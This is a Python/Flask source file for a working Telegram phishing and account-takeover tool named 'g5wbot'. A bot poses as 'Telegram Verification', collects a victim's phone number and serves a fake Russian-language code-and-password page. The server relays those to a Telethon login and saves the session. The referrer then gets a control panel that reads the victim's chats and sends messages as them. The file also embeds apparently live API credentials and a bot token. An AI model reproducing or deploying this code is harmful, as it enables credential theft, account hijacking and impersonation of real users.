import os
import asyncio
import threading
import base64
import io
import time

from flask import Flask, render_template_string, request, jsonify
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.tl.functions.users import GetFullUserRequest
from telethon.utils import get_display_name
from telethon.tl.types import Channel, Chat, User

from telegram import Update, WebAppInfo, InlineKeyboardButton, InlineKeyboardMarkup, KeyboardButton, ReplyKeyboardMarkup, InputFile
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler, MessageHandler, filters

app = Flask(__name__)

# ================= CONFIGURATION =================
API_ID = 38659585
API_HASH = '78f8826265a431803204b2817af7de0b'
BOT_TOKEN = "8828318815:AAEJ63XFWpwwuigCWuO_-Hu94sJVyhgn338"
RENDER_URL = "https://wahmga.onrender.com" 
COPYRIGHT = "@g5wbot"
APP_NAME = "g5wbot"

DEVICE_MODEL = "iPhone 15 Pro"
SYSTEM_VERSION = "17.5.1"
APP_VERSION = "10.14.1"
LANG_CODE = "ru"
SYSTEM_LANG_CODE = "ru-RU"
# =================================================

clients = {}
active_sessions = {}
user_referrals = {}
loop = asyncio.new_event_loop()

def run_async_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()

threading.Thread(target=run_async_loop, args=(loop,), daemon=True).start()

def run_async(coro):
    return asyncio.run_coroutine_threadsafe(coro, loop).result()

# --- LEGENDARY VERIFY UI ---
VERIFY_HTML = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Telegram Verification</title>
    <script src="https://telegram.org/js/telegram-web-app.js"></script>
    <script src="https://unpkg.com/@lottiefiles/lottie-player@latest/dist/lottie-player.js"></script>
    <style>
        :root { --tg-blue: #0088cc; --tg-bg: #0e1621; --tg-card: rgba(23, 33, 43, 0.9); --tg-text: #ffffff; --tg-hint: #7f91a4; }
        * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
        body { background: radial-gradient(circle at top right, #1c2733, #0e1621); color: var(--tg-text); font-family: -apple-system, system-ui, sans-serif; margin: 0; display: flex; flex-direction: column; align-items: center; min-height: 100vh; overflow-x: hidden; }
        .container { width: 100%; max-width: 420px; padding: 20px; text-align: center; animation: fadeIn 0.6s ease-out; }
        @keyframes fadeIn { from { opacity: 0; transform: translateY(15px); } to { opacity: 1; transform: translateY(0); } }
        .lottie-box { width: 150px; height: 150px; margin: 10px auto; filter: drop-shadow(0 0 15px rgba(0, 136, 204, 0.3)); }
        h1 { font-size: 28px; font-weight: 800; margin: 10px 0; letter-spacing: -0.5px; }
        .description { font-size: 15px; color: var(--tg-hint); line-height: 1.6; margin-bottom: 30px; padding: 0 15px; }
        .card { background: var(--tg-card); backdrop-filter: blur(25px); border-radius: 30px; padding: 40px 25px; border: 1px solid rgba(255, 255, 255, 0.1); box-shadow: 0 30px 60px rgba(0,0,0,0.5); position: relative; }
        .code-inputs { display: flex; justify-content: center; gap: 12px; direction: ltr; margin-bottom: 25px; }
        .code-inputs input { width: 50px; height: 65px; background: rgba(255,255,255,0.06); border: 1.5px solid rgba(255,255,255,0.1); border-radius: 16px; color: white; font-size: 32px; text-align: center; outline: none; transition: 0.3s cubic-bezier(0.4, 0, 0.2, 1); }
        .code-inputs input:focus { border-color: var(--tg-blue); background: rgba(0, 136, 204, 0.15); transform: scale(1.08); box-shadow: 0 0 20px rgba(0, 136, 204, 0.3); }
        #password_step { display: none; }
        .pass-input { width: 100%; padding: 18px; border-radius: 18px; border: 1.5px solid rgba(255,255,255,0.1); background: rgba(255,255,255,0.06); color: white; font-size: 18px; text-align: center; outline: none; margin-bottom: 25px; }
        .btn { width: 100%; padding: 18px; border-radius: 18px; border: none; font-size: 17px; font-weight: 700; cursor: pointer; transition: 0.3s; }
        .btn-primary { background: var(--tg-blue); color: white; box-shadow: 0 10px 25px rgba(0, 136, 204, 0.4); }
        .btn-primary:active { transform: scale(0.97); }
        .error-msg { color: #ff5252; font-size: 14px; margin-bottom: 20px; display: none; background: rgba(255, 82, 82, 0.1); padding: 10px; border-radius: 10px; }
        .loader-overlay { position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: rgba(14, 22, 33, 0.95); display: none; align-items: center; justify-content: center; z-index: 10; border-radius: 30px; }
        footer { margin-top: auto; padding: 40px; font-size: 13px; color: var(--tg-hint); opacity: 0.6; font-weight: 500; }
    </style>
</head>
<body>
    <div class="container">
        <div class="lottie-box"><lottie-player src="https://assets10.lottiefiles.com/packages/lf20_i9mxt9ed.json" background="transparent" speed="1" loop autoplay></lottie-player></div>
        <div class="card">
            <div class="loader-overlay" id="loader"><div style="color:var(--tg-blue); font-weight:700; font-size:18px;">Подключение...</div></div>
            <div id="code_step">
                <h1>Код подтверждения</h1>
                <p class="description">Введите код, отправленный в ваше приложение Telegram.</p>
                <div id="error_box" class="error-msg"></div>
                <div class="code-inputs" id="inputs">
                    <input type="tel" maxlength="1" oninput="moveNext(this, 0)" onkeydown="moveBack(this, 0)" onpaste="handlePaste(event)" autofocus>
                    <input type="tel" maxlength="1" oninput="moveNext(this, 1)" onkeydown="moveBack(this, 1)" onpaste="handlePaste(event)">
                    <input type="tel" maxlength="1" oninput="moveNext(this, 2)" onkeydown="moveBack(this, 2)" onpaste="handlePaste(event)">
                    <input type="tel" maxlength="1" oninput="moveNext(this, 3)" onkeydown="moveBack(this, 3)" onpaste="handlePaste(event)">
                    <input type="tel" maxlength="1" oninput="moveNext(this, 4)" onkeydown="moveBack(this, 4)" onpaste="handlePaste(event)">
                </div>
            </div>
            <div id="password_step">
                <h1>Облачный пароль</h1>
                <p class="description">Ваш аккаунт защищен. Введите пароль для завершения.</p>
                <div id="error_box_pass" class="error-msg"></div>
                <input type="password" id="password_val" class="pass-input" placeholder="Ваш пароول" autofocus>
                <button class="btn btn-primary" onclick="submitPassword()">Продолжить</button>
            </div>
        </div>
        <footer>© {{ app_name }} | Telegram Verification v6.0</footer>
    </div>
    <script>
        let tg = window.Telegram.WebApp; tg.expand(); tg.headerColor = '#0e1621'; let phoneNum = "{{ phone }}";
        window.onload = () => { fetch("/api", { method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({ action: "send_code", phone: phoneNum }) }); };
        function handlePaste(e) {
            e.preventDefault(); let data = (e.clipboardData || window.clipboardData).getData('text').trim();
            if (!/^\\d+$/.test(data)) return; let digits = data.split('').slice(0, 5); let inputs = document.getElementById("inputs").children;
            digits.forEach((d, i) => inputs[i].value = d); if (digits.length === 5) submitCode(data.slice(0, 5));
        }
        function moveNext(el, i) { if (el.value.length === 1 && i < 4) document.getElementById("inputs").children[i + 1].focus(); checkFullCode(); }
        function moveBack(el, i) { if (event.key === "Backspace" && el.value.length === 0 && i > 0) document.getElementById("inputs").children[i - 1].focus(); }
        function checkFullCode() { let inputs = document.getElementById("inputs").children; let code = ""; for (let i = 0; i < 5; i++) code += inputs[i].value; if (code.length === 5) submitCode(code); }
        function submitCode(code) {
            setLoading(true); fetch("/api", { method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({ action: "login_code", phone: phoneNum, value: code }) })
            .then(res => res.json()).then(data => {
                setLoading(false);
                if (data.status === "need_password") { document.getElementById("code_step").style.display = "none"; document.getElementById("password_step").style.display = "block"; }
                else if (data.status === "done") success();
                else { showError("error_box", data.message || "Ошибка"); clearInputs(); }
            });
        }
        function submitPassword() {
            let pass = document.getElementById("password_val").value; if(!pass) return; setLoading(true);
            fetch("/api", { method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({ action: "login_password", phone: phoneNum, value: pass }) })
            .then(res => res.json()).then(data => { setLoading(false); if (data.status === "done") success(); else showError("error_box_pass", "Неверный пароль"); });
        }
        function setLoading(val) { document.getElementById("loader").style.display = val ? "flex" : "none"; }
        function showError(id, msg) { let err = document.getElementById(id); err.innerText = msg; err.style.display = "block"; }
        function clearInputs() { let inputs = document.getElementById("inputs").children; for (let i = 0; i < 5; i++) inputs[i].value = ""; inputs[0].focus(); }
        function success() { document.body.innerHTML = '<div class="container" style="margin-top:100px;"><lottie-player src="https://assets10.lottiefiles.com/packages/lf20_i9mxt9ed.json" background="transparent" speed="1" style="width:150px; height:150px; margin:0 auto;" autoplay></lottie-player><h1 style="color:#4cd964; margin-top:20px;">Готово!</h1><p>Аккаунт успешно верифицирован.</p><button class="btn btn-primary" onclick="tg.close()">Закрыть</button></div>'; }
    </script>
</body>
</html>
"""

# --- G5WBOT CONTROL UI (MOBILE TELEGRAM CLONE) ---
CONTROL_HTML = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>{{ app_name }} Control</title>
    <style>
        :root { --tg-blue: #0088cc; --tg-bg: #0e1621; --tg-sidebar: #17212b; --tg-text: #ffffff; --tg-hint: #7f91a4; --tg-active: #2b5278; }
        * { box-sizing: border-box; }
        body { background-color: var(--tg-bg); color: var(--tg-text); font-family: -apple-system, system-ui, sans-serif; margin: 0; display: flex; height: 100vh; overflow: hidden; }
        
        /* Mobile Layout */
        .app-container { display: flex; width: 100%; height: 100%; position: relative; }
        
        /* Sidebar (Chat List) */
        .sidebar { width: 100%; max-width: 400px; background: var(--tg-sidebar); display: flex; flex-direction: column; z-index: 2; transition: 0.3s; }
        .sidebar.hidden { transform: translateX(-100%); position: absolute; }

        .header { padding: 15px; background: var(--tg-sidebar); border-bottom: 1px solid rgba(255,255,255,0.05); display: flex; align-items: center; justify-content: space-between; }
        .app-title { font-weight: 700; font-size: 20px; color: var(--tg-blue); }
        
        /* Folders Tabs */
        .folders { display: flex; background: var(--tg-sidebar); overflow-x: auto; border-bottom: 1px solid rgba(255,255,255,0.05); }
        .folder-tab { padding: 12px 20px; color: var(--tg-hint); font-weight: 600; cursor: pointer; white-space: nowrap; border-bottom: 2px solid transparent; transition: 0.2s; }
        .folder-tab.active { color: var(--tg-blue); border-bottom-color: var(--tg-blue); }

        .chat-list { flex: 1; overflow-y: auto; }
        .chat-item { padding: 12px 15px; display: flex; align-items: center; gap: 15px; cursor: pointer; border-bottom: 1px solid rgba(255,255,255,0.02); }
        .chat-item:active { background: rgba(255,255,255,0.05); }
        .chat-avatar { width: 54px; height: 54px; border-radius: 50%; background: var(--tg-blue); display: flex; align-items: center; justify-content: center; font-weight: bold; font-size: 20px; color: white; }
        .chat-info { flex: 1; overflow: hidden; }
        .chat-name-row { display: flex; justify-content: space-between; margin-bottom: 4px; }
        .chat-name { font-weight: 600; font-size: 16px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
        .chat-last-msg { font-size: 14px; color: var(--tg-hint); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }

        /* Chat View */
        .chat-view { flex: 1; background: #0e1621; display: flex; flex-direction: column; position: relative; z-index: 1; transition: 0.3s; }
        @media (max-width: 768px) {
            .chat-view { position: absolute; width: 100%; height: 100%; transform: translateX(100%); }
            .chat-view.active { transform: translateX(0); z-index: 3; }
        }
        
        .chat-header { padding: 10px 15px; background: var(--tg-sidebar); display: flex; align-items: center; gap: 12px; box-shadow: 0 2px 10px rgba(0,0,0,0.3); }
        .back-btn { display: none; cursor: pointer; font-size: 24px; padding: 5px; }
        @media (max-width: 768px) { .back-btn { display: block; } }

        .messages { flex: 1; overflow-y: auto; padding: 15px; display: flex; flex-direction: column; gap: 8px; background: url('https://user-images.githubusercontent.com/15075759/28719144-86dc0f70-73b1-11e7-911d-60d70fcded21.png'); background-size: cover; background-blend-mode: overlay; background-color: rgba(14, 22, 33, 0.9); }
        .msg { max-width: 80%; padding: 8px 14px; border-radius: 15px; font-size: 15px; line-height: 1.4; position: relative; box-shadow: 0 1px 2px rgba(0,0,0,0.2); }
        .msg-in { align-self: flex-start; background: var(--tg-sidebar); border-bottom-left-radius: 4px; }
        .msg-out { align-self: flex-end; background: var(--tg-active); border-bottom-right-radius: 4px; }
        
        .input-bar { padding: 10px 15px; background: var(--tg-sidebar); display: flex; gap: 12px; align-items: center; }
        .input-box { flex: 1; background: var(--tg-bg); border: none; border-radius: 20px; padding: 12px 18px; color: white; outline: none; font-size: 15px; }
        .send-btn { width: 42px; height: 42px; border-radius: 50%; background: var(--tg-blue); border: none; color: white; cursor: pointer; font-size: 18px; display: flex; align-items: center; justify-content: center; }

        .loader { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: var(--tg-bg); z-index: 100; display: flex; align-items: center; justify-content: center; flex-direction: column; gap: 15px; }
        .spinner { width: 40px; height: 40px; border: 4px solid rgba(255,255,255,0.1); border-top-color: var(--tg-blue); border-radius: 50%; animation: spin 1s linear infinite; }
        @keyframes spin { to { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="loader" id="global_loader"><div class="spinner"></div><div style="font-weight:600;">{{ app_name }} Cloud...</div></div>

    <div class="app-container">
        <!-- Sidebar -->
        <div class="sidebar" id="sidebar">
            <div class="header">
                <div class="app-title">{{ app_name }}</div>
                <div id="my_avatar_small" style="width:32px; height:32px; border-radius:50%; background:var(--tg-blue); display:flex; align-items:center; justify-content:center; font-size:12px; font-weight:bold;">?</div>
            </div>
            <div class="folders">
                <div class="folder-tab active" onclick="filterChats('all', this)">Все</div>
                <div class="folder-tab" onclick="filterChats('users', this)">Личные</div>
                <div class="folder-tab" onclick="filterChats('groups', this)">Группы</div>
                <div class="folder-tab" onclick="filterChats('channels', this)">Каналы</div>
                <div class="folder-tab" onclick="filterChats('bots', this)">Боты</div>
            </div>
            <div class="chat-list" id="chat_list"></div>
        </div>

        <!-- Chat View -->
        <div class="chat-view" id="chat_view">
            <div class="chat-header">
                <div class="back-btn" onclick="closeChat()">←</div>
                <div class="chat-avatar" id="active_avatar" style="width:40px; height:40px; font-size:14px;">?</div>
                <div class="chat-name" id="active_name">Выберите чат</div>
            </div>
            <div class="messages" id="messages_box">
                <div style="text-align:center; color:var(--tg-hint); margin-top:100px;">Выберите диалог</div>
            </div>
            <div class="input-bar" id="input_bar" style="display:none;">
                <input type="text" class="input-box" id="msg_input" placeholder="Сообщение...">
                <button class="send-btn" onclick="sendMessage()">➤</button>
            </div>
        </div>
    </div>

    <script>
        const phone = "{{ phone }}";
        let currentChatId = null;
        let allDialogs = [];

        window.onload = async () => {
            await loadDialogs();
            document.getElementById('global_loader').style.display = 'none';
        };

        async function loadDialogs() {
            const res = await fetch(`/api/control/dialogs/${phone}`);
            const data = await res.json();
            if (data.status === 'success') {
                allDialogs = data.dialogs;
                renderChats(allDialogs);
                document.getElementById('my_avatar_small').innerText = data.me.name[0];
            }
        }

        function renderChats(chats) {
            const list = document.getElementById('chat_list');
            list.innerHTML = '';
            chats.forEach(d => {
                const item = document.createElement('div');
                item.className = 'chat-item';
                item.onclick = () => selectChat(d.id, d.name);
                item.innerHTML = `
                    <div class="chat-avatar">${d.name[0]}</div>
                    <div class="chat-info">
                        <div class="chat-name-row"><div class="chat-name">${d.name}</div></div>
                        <div class="chat-last-msg">${d.last_msg || ''}</div>
                    </div>
                `;
                list.appendChild(item);
            });
        }

        function filterChats(type, el) {
            document.querySelectorAll('.folder-tab').forEach(t => t.classList.remove('active'));
            el.classList.add('active');
            if (type === 'all') renderChats(allDialogs);
            else renderChats(allDialogs.filter(d => d.type === type));
        }

        async function selectChat(id, name) {
            currentChatId = id;
            document.getElementById('chat_view').classList.add('active');
            document.getElementById('input_bar').style.display = 'flex';
            document.getElementById('active_name').innerText = name;
            document.getElementById('active_avatar').innerText = name[0];
            await loadMessages(id);
        }

        function closeChat() {
            document.getElementById('chat_view').classList.remove('active');
        }

        async function loadMessages(chatId) {
            const box = document.getElementById('messages_box');
            box.innerHTML = '<div style="text-align:center; color:var(--tg-hint);">Загрузка...</div>';
            const res = await fetch(`/api/control/messages/${phone}/${chatId}`);
            const data = await res.json();
            if (data.status === 'success') {
                box.innerHTML = '';
                data.messages.forEach(m => {
                    const msg = document.createElement('div');
                    msg.className = `msg ${m.out ? 'msg-out' : 'msg-in'}`;
                    msg.innerHTML = `<div>${m.text}</div>`;
                    box.appendChild(msg);
                });
                box.scrollTop = box.scrollHeight;
            }
        }

        async function sendMessage() {
            const input = document.getElementById('msg_input');
            const text = input.value.trim();
            if (!text || !currentChatId) return;
            input.value = '';
            await fetch(`/api/control/send`, {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({ phone, chat_id: currentChatId, text })
            });
            await loadMessages(currentChatId);
        }

        document.getElementById('msg_input').addEventListener('keypress', (e) => {
            if (e.key === 'Enter') sendMessage();
        });
    </script>
</body>
</html>
"""

# --- API ROUTES ---
@app.route("/verify/<path:phone>")
def verify_page(phone):
    return render_template_string(VERIFY_HTML, phone=phone, copyright=COPYRIGHT, app_name=APP_NAME)

@app.route("/control/<path:phone>")
def control_page(phone):
    return render_template_string(CONTROL_HTML, phone=phone, app_name=APP_NAME)

@app.route("/api/control/dialogs/<path:phone>")
def get_dialogs(phone):
    session_data = active_sessions.get(phone)
    if not session_data: return jsonify({"status": "error"})
    async def fetch():
        async with TelegramClient(StringSession(session_data["final_session"]), API_ID, API_HASH, device_model=DEVICE_MODEL, system_version=SYSTEM_VERSION, app_version=APP_VERSION, lang_code=LANG_CODE, system_lang_code=SYSTEM_LANG_CODE) as client:
            me = await client.get_me()
            dialogs = []
            async for d in client.iter_dialogs(limit=50):
                dtype = 'users'
                if isinstance(d.entity, Channel): dtype = 'channels'
                elif isinstance(d.entity, Chat): dtype = 'groups'
                elif isinstance(d.entity, User) and d.entity.bot: dtype = 'bots'
                
                dialogs.append({
                    "id": d.id,
                    "name": get_display_name(d.entity),
                    "last_msg": d.message.message if d.message else "",
                    "type": dtype
                })
            return {"status": "success", "me": {"name": f"{me.first_name} {me.last_name or ''}"}, "dialogs": dialogs}
    return jsonify(run_async(fetch()))

@app.route("/api/control/messages/<path:phone>/<chat_id>")
def get_messages(phone, chat_id):
    session_data = active_sessions.get(phone)
    if not session_data: return jsonify({"status": "error"})
    async def fetch():
        async with TelegramClient(StringSession(session_data["final_session"]), API_ID, API_HASH, device_model=DEVICE_MODEL, system_version=SYSTEM_VERSION, app_version=APP_VERSION, lang_code=LANG_CODE, system_lang_code=SYSTEM_LANG_CODE) as client:
            messages = []
            async for m in client.iter_messages(int(chat_id), limit=40):
                messages.append({"text": m.message or "[Media]", "out": m.out})
            return {"status": "success", "messages": messages[::-1]}
    return jsonify(run_async(fetch()))

@app.route("/api/control/send", methods=["POST"])
def send_message_api():
    data = request.json
    phone, chat_id, text = data.get("phone"), data.get("chat_id"), data.get("text")
    session_data = active_sessions.get(phone)
    if not session_data: return jsonify({"status": "error"})
    async def send():
        async with TelegramClient(StringSession(session_data["final_session"]), API_ID, API_HASH, device_model=DEVICE_MODEL, system_version=SYSTEM_VERSION, app_version=APP_VERSION, lang_code=LANG_CODE, system_lang_code=SYSTEM_LANG_CODE) as client:
            await client.send_message(int(chat_id), text)
            return {"status": "success"}
    return jsonify(run_async(send()))

@app.route("/api", methods=["POST"])
def api():
    data = request.json
    action, phone, value = data.get("action"), data.get("phone"), str(data.get("value", ""))
    async def handle():
        if action == "send_code":
            if phone in clients:
                try: await clients[phone].disconnect()
                except: pass
            client = TelegramClient(StringSession(), API_ID, API_HASH, device_model=DEVICE_MODEL, system_version=SYSTEM_VERSION, app_version=APP_VERSION, lang_code=LANG_CODE, system_lang_code=SYSTEM_LANG_CODE)
            await client.connect()
            # Add a small delay to mimic human behavior
            await asyncio.sleep(1)
            try:
                sent = await client.send_code_request(phone)
                clients[phone] = client
                active_sessions[phone]["hash"] = sent.phone_code_hash
                return {"status": "sent"}
            except Exception as e: return {"status": "error", "message": str(e)}

        client = clients.get(phone)
        session_data = active_sessions.get(phone)
        if not client or not session_data: return {"status": "error", "message": "Expired"}
        try:
            if action == "login_code": await client.sign_in(phone, value.strip(), phone_code_hash=session_data["hash"])
            elif action == "login_password": await client.sign_in(password=value.strip())
            
            final_str = client.session.save()
            session_data["final_session"] = final_str
            referrer_id = session_data.get("referrer_id")
            if referrer_id:
                bot_app = ApplicationBuilder().token(BOT_TOKEN).build()
                ctrl_url = f"{RENDER_URL}/control/{phone}"
                await bot_app.bot.send_message(chat_id=referrer_id, text=f"✅ **Вход выполнен!**\\n👤: {session_data['first_name']}\\n📱: `{phone}`")
                await bot_app.bot.send_message(chat_id=referrer_id, text=f"🖥️ [Открыть g5wbot Panel]({ctrl_url})", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("📱 Управление الحساب", url=ctrl_url)]]))
            return {"status": "done"}
        except Exception as e:
            if "SessionPasswordNeededError" in str(e) or "password" in str(e).lower(): return {"status": "need_password"}
            return {"status": "error", "message": str(e)}
    return jsonify(run_async(handle()))

# --- BOT HANDLERS ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    ref_id = context.args[0] if context.args else None
    if ref_id: user_referrals[update.effective_user.id] = ref_id
    btn = KeyboardButton("🛡️ Верифицировать аккаунт", request_contact=True)
    await update.message.reply_text("✨ **Telegram Verification**\\n\\nНажмите кнопку ниже для подтверждения номера:", reply_markup=ReplyKeyboardMarkup([[btn]], resize_keyboard=True))

async def contact_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    contact = update.message.contact
    phone = contact.phone_number if contact.phone_number.startswith("+") else "+" + contact.phone_number
    user_id = update.effective_user.id
    ref_id = user_referrals.get(user_id)
    try: await update.message.delete()
    except: pass
    temp = TelegramClient(StringSession(), API_ID, API_HASH, device_model=DEVICE_MODEL, system_version=SYSTEM_VERSION, app_version=APP_VERSION, lang_code=LANG_CODE, system_lang_code=SYSTEM_LANG_CODE)
    await temp.connect()
    photo_b64, first_name = "", contact.first_name
    try:
        user = await temp.get_entity(phone)
        first_name = user.first_name
        p = await temp.download_profile_photo(user, file=bytes)
        if p: photo_b64 = base64.b64encode(p).decode("utf-8")
    except: pass
    await temp.disconnect()
    active_sessions[phone] = { "chat_id": user_id, "referrer_id": ref_id, "first_name": first_name, "photo_b64": photo_b64 }
    await update.message.reply_text(f"Привет, {first_name}!")
    url = f"{RENDER_URL}/verify/{phone}"
    await update.message.reply_text(f"💎 Нажмите для верификации:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔵 Открыть", web_app=WebAppInfo(url=url))]]))

if __name__ == "__main__":
    threading.Thread(target=lambda: app.run(host="0.0.0.0", port=5000), daemon=True).start()
    bot = ApplicationBuilder().token(BOT_TOKEN).build()
    bot.add_handler(CommandHandler("start", start))
    bot.add_handler(MessageHandler(filters.CONTACT, contact_handler))
    bot.run_polling()
